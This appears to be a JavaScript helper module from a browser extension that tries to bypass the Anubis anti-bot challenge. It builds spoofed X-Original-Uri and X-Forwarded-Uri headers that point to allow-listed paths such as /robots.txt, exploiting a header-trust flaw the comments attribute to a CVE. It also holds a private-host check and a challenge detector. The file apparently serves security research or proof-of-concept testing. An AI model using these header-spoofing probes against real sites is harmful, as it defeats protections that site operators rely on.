// bypass.js — helpers for the policy-finding full bypass attempt.
//
// Anubis v1.22.0..<v1.26.0-pre1 trusts X-Original-URI in direct mode
// (CVE-2026-62314), and v1.29.x trusts X-Original-Uri in subrequest mode
// (docs/anubis-additional-findings.md, Finding A). Both accept a path covered
// by the shipped keep-internet-working ALLOW rules when the reverse proxy
// forwards the client header. The extension tries those probes before solving.
(() => {
  "use strict";

  const PROBE_PATHS = [
    "/.well-known/security.txt",
    "/robots.txt",
    "/favicon.ico",
    "/sitemap.xml",
  ];

  /** Loopback / private literal hostnames (no DNS resolution in the page). */
  function isPrivateHost(hostname) {
    const host = String(hostname || "").replace(/^\[|\]$/g, "").toLowerCase();
    if (!host) return false;
    if (host === "localhost" || host.endsWith(".localhost") || host === "::1") {
      return true;
    }
    if (/^127\./.test(host) || /^10\./.test(host) || /^192\.168\./.test(host)) {
      return true;
    }
    if (/^169\.254\./.test(host)) return true;
    const m = /^172\.(\d+)\./.exec(host);
    if (m) {
      const second = Number(m[1]);
      return second >= 16 && second <= 31;
    }
    if (/^f[cd][0-9a-f]{2}:/.test(host)) return true; // fc00::/7
    return false;
  }

  function looksLikeChallenge(text) {
    const body = String(text || "");
    return body.includes("anubis_challenge") ||
      /id\s*=\s*["']anubis_challenge["']/i.test(body);
  }

  function headersFor(probe) {
    return {
      "X-Original-Uri": probe,
      "X-Forwarded-Uri": probe,
    };
  }

  globalThis.AnubisBypass = { PROBE_PATHS, isPrivateHost, looksLikeChallenge, headersFor };
})();
